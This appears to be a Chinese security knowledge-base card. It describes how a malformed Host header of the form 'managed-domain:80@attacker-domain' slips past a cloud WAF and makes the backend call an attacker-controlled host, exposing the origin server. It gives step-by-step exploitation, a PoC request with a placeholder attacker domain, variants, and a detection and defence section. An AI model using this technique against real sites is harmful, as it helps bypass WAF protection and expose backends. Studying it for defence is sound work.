---
id: web-generic-ssrf-host-header-userinfo-at-waf-routing
title: '云 WAF 容忍 Host: 受管域:端口@攻击者域 的端口段并仍路由到受管域；受管域后端把 Host 原文拼成 URL 后按 userinfo 解析，以「受管域:端口」为凭据向攻击者域发 Basic 认证并暴露后端位置'
type: scenario
domain: web
path: web/generic/ssrf
technique: host-header-userinfo-backend-url-authority-waf-routing
tags:
- web
- ssrf
- host-header
- userinfo
- parsing-differential
- waf-bypass
- cloud-waf
- routing
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1512
  verified_at: '2026-12-22T07:14:44+08:00'
  notes: 已对照原文核对：云 WAF 对 Host 端口段宽容、请求仍路由到受管域、后端把 Host 原文拼为 URL 按 userinfo 向攻击者域认证（用户名=受管域、密码=端口）并暴露后端位置的描述与原文一致；原文未给版本、无 CVE；域名已匿名化为占位符，已去除工具名。
url: /docs/web/generic/ssrf/web-generic-ssrf-host-header-userinfo-at-waf-routing/
draft: false
kb_aliases:
- Host 头 userinfo 解析差异
- Host 端口段带 @ 云 WAF
- Host: a:80@b 后端拼 URL
- Host authority 混淆 云 WAF
- WAF 宽容 Host 端口 userinfo
- backend Host header URL userinfo auth
---

## 一句话结论

按 Host 选路的云 WAF 若对 Host 的「端口」段解析过于宽松，会接受 `Host: <受管域>:<端口>@<攻击者域>` 并仍把它「正确」路由到 `<受管域>` 站点；而受管域后端又会把这个 Host 原文拼成 URL `http://<受管域>:<端口>@<攻击者域>/`，按 URL authority 的 userinfo 语法把它解析为「用户名 `<受管域>`、密码 `<端口>`、主机 `<攻击者域>`」，于是后端尝试用这组凭据向攻击者域发 Basic 认证请求。攻击者由此拿到来自后端的回连，暴露后端服务器位置，并可以绕过云 WAF 直接访问后端。

## 原理

- **云 WAF 按 Host 选路**：SaaS 云 WAF 依据 `Host` 头识别请求属于哪个受管站点、把请求转发到对应源站/后端。常规的 Host 伪造（换内网 IP 等）会被这种按站点匹配的机制挡住。
- **WAF 对 Host 端口段的宽容解析**：原文发现，只要 `Host` 的冒号前仍是受管站点域名、冒号后的「端口」被 WAF 当作允许的端口解析，即使端口段里带 `@<攻击者域>`（如 `<受管域>:80@<攻击者域>`），WAF 仍会认为站点是 `<受管域>` 并把请求路由到它——也就是畸形 Host 被放行进到了受管域后端。
- **后端把 Host 原文拼成 URL**：受管域某后端把收到的 Host 头原样拼成链接/URL：`http://<受管域>:80@<攻击者域>/`。按 RFC 3986 authority 语法，最后一个 `@` 之前是 userinfo（`<受管域>:80`，冒号前为用户名、后为密码），`@` 之后才是主机 `<攻击者域>`。
- **出站认证**：后端对该 URL 发起的请求实际连向 `<攻击者域>`，并把 userinfo 当作 Basic 认证：用户名 `<受管域>`、密码 `80`（原文：attempting to authenticate to `<攻击者域>` with the username `<受管域>` and the password `80`）。
- **收益**：攻击者收到来自后端的 DNS 解析与 HTTP 请求（含 Authorization 头及来源 IP），由此暴露后端服务器的位置；原文据此绕过云 WAF 的保护、直接访问后端（accessing the backend directly），同时打开了新的后端攻击面。
- **与「Host 路由型 SSRF」的区别**：WAF 没有被诱导路由到攻击者；请求仍进了受管站点，出站发生在受管域后端把 Host 原文当 URL 处理的环节——是 WAF 与后端两个解析器的差异（WAF 看冒号前，后端 URL 解析器看 `@` 后）。
- **边界**：WAF 若严格校验 Host（拒绝 `@`、要求端口为纯数字）即失效；后端若不把 Host 原文拼成 URL/发请求、或所用 HTTP 客户端不解析 userinfo，也不会回连。

## 触发条件

- 目标位于按 Host 选路的云 WAF 之后；WAF 对 Host 的端口字段宽容，能接受 `<受管域>:<端口>@<攻击者域>` 并仍路由到 `<受管域>`。
- 受管域后端存在把 Host 头原文拼进 URL 并访问的逻辑（链接生成、重定向、回调、授权/SSO、健康检查等）。
- 后端出站可到达攻击者域名，攻击者可观察 DNS/HTTP 回连及请求头。
- 后端回连会暴露其出口 IP/位置（用于后续绕过 WAF 直接访问后端）。

## 利用步骤

1. 确认目标在按 Host 选路的云 WAF 后：`Host: <受管域>` 正常进入源站；换未知 Host 被拒或被路由到默认站点。
2. 准备回连域名（公共 OOB 回连平台或自建，能记录 DNS、HTTP 源 IP 与 Authorization 头）。
3. 发送 `GET /` + `Host: <受管域>:<WAF允许的端口>@<攻击者域>`；保持 Host 的冒号前为受管站点域名。
4. 看响应是否是受管域正常响应（说明 WAF 仍路由到了受管域），而不是被 400/403 拒绝。
5. 在回连侧观察来自后端的 DNS 查询与 HTTP 请求：检查是否有 `Authorization: Basic base64("<受管域>:<端口>")`，并记录源 IP。
6. 由回连源 IP/DNS 行为确定后端服务器位置；用该位置/出口直接访问后端，绕过云 WAF（原文的利用结果）。可再对后端其它路径做探测，扩大攻击面。

## PoC

```http
GET / HTTP/1.1
Host: <managed-domain>:80@<attacker-domain>
Connection: close
```

后端创建的 URL：

```text
http://<managed-domain>:80@<attacker-domain>/
```

攻击者回连侧预期看到：

```http
GET / HTTP/1.1
Host: <attacker-domain>
Authorization: Basic <base64("<managed-domain>:80")>
```

（原文只说明后端尝试用 `<managed-domain>` 为用户名、`80` 为密码向 `<attacker-domain>` 认证；具体是 Authorization 头还是其它认证方式取决于后端的 HTTP 客户端，本卡按 URL userinfo 的标准行为描述。）

## 变体与关联

- 变体：端口换成 WAF 允许的其它值（如 443/8443，按目标 WAF 实际允许范围）；`Host: <受管域>@<攻击者域>`（无端口）、`%40` 编码、多个 `@` 等解析差异变体。
- 变体：即使 WAF 不放行，也可以直接找能拼 Host 为 URL 的后端入口来触发同样的回连（绕过 WAF 的探测路径）。
- 关联：[[web-generic-ssrf-host-header-routing-ssrf]]（Host 路由 SSRF）、[[web-generic-host-header-port-waf-bypass]]（WAF 按 Host/端口的作用域差异）、[[web-generic-ssrf-url-userinfo-prefix-allowlist-bypass]]、[[web-generic-ssrf-haproxy-absolute-uri-apache-host-routing]]、[[web-generic-ssrf-cracking-the-lens-uribuilder-raw-uri-userinfo-bypass]]、[[web-generic-ssrf-cracking-the-lens-hidden-header-request-line-probe]]。
- 关联同文卡：[[web-generic-ssrf-host-routing-line-protocol-admin-content-length-command-injection]]、[[web-generic-ssrf-host-value-path-normalization-wildcard-loopback-ssrf]]、[[web-generic-ssrf-cache-prefetch-absolute-img-url-xss-to-ssrf]]、[[web-generic-ssrf-absolute-form-request-target-host-override-whitelist]]。
- 边界：WAF 拒绝含 `@` 的 Host 或只接受纯数字端口时该入口失效；后端若无「Host 原文拼 URL」的行为则不成立。

## 检测与防御

- WAF/边缘层严格校验 Host：只接受 `host[:port]` 形式，host 必须在受管站点白名单内、port 必须纯数字；拒绝 `@`、userinfo 与空格。
- 后端不要用 Host 原文拼 URL；需要回源/生成链接时用白名单映射后的常量主机名，并固定 scheme/前缀；对拼进 URL 的字符串做结构化校验，拒绝 userinfo 语法（`@`）。
- 出站请求中严禁携带从 Host 派生的凭据；监控后端向未知域名的出站 DNS/HTTP。
- 检测：Host 头含 `@`；受管域后端向未登记域名/外部域发起带 Basic 认证的请求；WAF 日志里 Host 端口字段含异常字符。
